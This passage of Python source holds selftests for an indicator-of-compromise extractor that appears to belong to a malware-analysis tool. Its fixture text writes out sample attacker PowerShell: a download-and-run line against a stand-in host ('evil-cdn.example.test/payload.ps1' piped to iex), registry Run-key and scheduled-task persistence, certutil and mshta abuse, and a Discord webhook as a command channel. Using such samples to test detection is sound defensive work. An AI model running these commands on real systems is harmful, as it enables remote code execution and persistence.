            added = ctx.add_ioc(ioc["type"], ioc["value"], source, ioc.get("context", ""))
            if added is not None:
                _ioc_record(ctx, layer, added.type, added.value, verified)


# --- selftests -----------------------------------------------------------------

@selftest("ioc: extraction, defanged input, false positives", "ioc")
def _st_ioc_extract() -> None:
    text = r"""
    $u = 'hxxps://evil-cdn[.]example[.]test/payload.ps1'
    $wc = New-Object System.Net.WebClient; $wc.DownloadString($u) | iex
    Start-Process script.ps1; . .\helper.vbs
    $c2 = "198.51.100.23"; [Version]"4.0.0.0"; ping 127.0.0.1 -n 3
    contact: ops@login.example.test   host: cdn2.example.com
    reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v upd /d x
    New-ItemProperty -Path HKLM:\Software\Classes\x -Name y
    schtasks /create /tn "Updater Task" /tr calc /sc onlogon
    certutil.exe -urlcache -split -f x.bin ; mshta vbscript:close ; net user ; reg query x
    $m = New-Object System.Threading.Mutex($false, "Global\npa_test_mutex")
    $wc.Headers.Add('User-Agent', 'NPA-Test-Agent/1.0')
    Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
    bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq  0x52908400098527886E0F7030069857D2E4169EE7
    https://discord.com/api/webhooks/123456/abcDEF-ghi
    2001:db8::1 at C:\Users\Public\stage2.exe and %APPDATA%\Microsoft\x.dll T1059.001
    """
    got = extract_iocs_text(text, "Layer 1 PowerShell")
    by: dict[str, set[str]] = collections.defaultdict(set)
    for i in got:
        by[i["type"]].add(i["value"])
        assert i["source"] == "Layer 1 PowerShell"
    assert "https://evil-cdn.example.test/payload.ps1" in by["url"], by["url"]
    assert {"evil-cdn.example.test", "cdn2.example.com"} <= by["domain"], by["domain"]
    for fp in ("script.ps1", "helper.vbs", "system.net.webclient", "system.net", "payload.ps1",
               "system.threading.mutex"):
        assert fp not in by["domain"], (fp, by["domain"])
    assert "198.51.100.23" in by["ip"] and "4.0.0.0" not in by["ip"] and "127.0.0.1" not in by["ip"]
    assert "2001:db8::1" in by["ip"], by["ip"]
    assert "ops@login.example.test" in by["email"]
    assert any(r.startswith("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run") for r in by["registry"])
    assert any(r.startswith("HKLM\\Software\\Classes") for r in by["registry"]), by["registry"]
    assert "Updater Task" in by["task"]
    assert {"certutil", "mshta", "schtasks", "net", "reg"} <= by["lolbin"], by["lolbin"]
    assert "Global\\npa_test_mutex" in by["mutex"], by["mutex"]
    assert "NPA-Test-Agent/1.0" in by["user_agent"] and any(u.startswith("Mozilla/5.0") for u in by["user_agent"])
    assert "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq" in by["wallet"], by["wallet"]
    assert "0x52908400098527886E0F7030069857D2E4169EE7" in by["wallet"]
    assert any("discord.com/api/webhooks" in c for c in by["c2_channel"])
    assert any(p.lower().startswith("c:\\users\\public\\stage2.exe") for p in by["path"]), by["path"]
    assert any(p.upper().startswith("%APPDATA%") for p in by["path"])
    assert "T1059.001" in by["attack"] and "stage2.exe" in by["filename"]
    d = next(i for i in got if i["value"] == "https://evil-cdn.example.test/payload.ps1")
    assert d["defanged"] == "hxxps://evil-cdn[.]example[.]test/payload.ps1"
    # random base58-looking strings / hex constants are not wallets
    assert not [i for i in extract_iocs_text("1BoatSLRHtKNngkdXEeobR76b53LETtpyX 0x" + "0" * 40)
                if i["type"] == "wallet"]
    assert not extract_iocs_text("Write-Host \"hello\"")


@selftest("ioc: provenance and verified_local for AI-proposed layers", "ioc")
def _st_ioc_provenance() -> None:
    ctx = AnalysisContext(b"x", "p.ps1")
    try:
        root = ctx.add_layer(b"$a = 'local.example.test'")
        root.kind, root.lang = "script", "powershell"
        ai = ctx.add_layer(b"$u = 'http://halluc.example.test/x'", root,
                           Child(b"", "AI recipe", "ai:fake", recipe_id="cand-missing"))
        ai.kind, ai.lang = "script", "powershell"
        _ioc_layer_extractor(ctx, root)
        _ioc_layer_extractor(ctx, ai)
        assert root.meta["verified_local"] is True and ai.meta["verified_local"] is False
        assert ioc_is_verified(ctx, "domain", "local.example.test")
        assert not ioc_is_verified(ctx, "url", "http://halluc.example.test/x")
        assert not ioc_is_verified(ctx, "domain", "halluc.example.test")
        vals = {i["value"] for i in verified_iocs(ctx)}
        assert "local.example.test" in vals and "halluc.example.test" not in vals
        prov = ctx.to_report()["document"]["ioc_provenance"]
        assert any(e["engine"] == "ai:fake" and e["layer_id"] == ai.id for e in prov)
        ctx.add_ioc("url", "http://doc.example.test/", "hyperlink in document.xml")
        assert ioc_is_verified(ctx.to_report(), "url", "http://doc.example.test/")
        # an AI layer is verified when the recipe re-runs locally to the same bytes
        saved = dict(REG.services)
        try:
            REG.services["recipe_get"] = lambda rid: {"id": rid, "steps": [{"op": "reverse"}]}
            REG.services["recipe_run"] = lambda r, d: d[::-1]
            ai2 = ctx.add_layer(root.data[::-1], root, Child(b"", "AI recipe", "ai:fake", recipe_id="r1"))
            assert layer_verified_local(ctx, ai2) is True
        finally:
            REG.services.clear()
            REG.services.update(saved)
    finally:
        ctx.cleanup()


@selftest("ioc: concatenated URLs, IPv4 URLs, dotless hosts, XML namespaces, scheme case", "ioc")
def _st_ioc_concat() -> None:
    def vals(text: str, typ: str) -> set[str]:
        return {i["value"] for i in extract_iocs_text(text) if i["type"] == typ}
    assert "https://cdn.example.test/a.ps1" in vals('u = "htt" + "ps://cdn.exa" & "mple.test/a.ps1"', "url")
    assert "http://198.51.100.7/x/y.bin" in vals("$u='http://198.51.100.7/x/y.bin'", "url")
    assert "198.51.100.7" in vals("$u='http://198.51.100.7/x/y.bin'", "ip")
    assert not vals('$u = "https://" + $h; $v = "https://off"', "url"), vals('$v = "https://off"', "url")
    assert vals("http://localhost/x", "url")
    x = '<Window xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation"><TextBlock/></Window>'
    assert not vals(x, "url") and not vals(x, "domain"), (vals(x, "url"), vals(x, "domain"))
    assert vals('GetObject("script:hTtPs://cdn.example.test/g1")', "url") == {"https://cdn.example.test/g1"}


@selftest("ioc: PKI/DoH strings of binaries suppressed, padded text compacted", "ioc")
def _st_ioc_infra() -> None:
    assert _ioc_infra_noise("url", "http://crl.sectigo.com/x.crl") and _ioc_infra_noise("ip", "8.8.8.8")
    assert _ioc_infra_noise("domain", "ocsp.example.test") and not _ioc_infra_noise("domain", "cdn.example.test")
    pad = ":" * 3_000_000 + "\nu = \"https://cdn.example.test/a\"\n" + ("x = 1\n" * 200_000)
    c = _ioc_compact(pad)
    assert len(c) < 1000 and "https://cdn.example.test/a" in c, len(c)
    ctx = AnalysisContext(b"x", "p.bin")
    try:
        lyr = ctx.add_layer(b"MZ\x00\x00http://crl.sectigo.com/r.crl\x00\x00http://cdn.example.test/p.bin\x00")
        lyr.kind = "pe"
        _ioc_layer_extractor(ctx, lyr)
        vals = {i.value for i in ctx.iocs.values()}
        assert "http://cdn.example.test/p.bin" in vals and not any("sectigo" in v for v in vals), vals
    finally:
        ctx.cleanup()
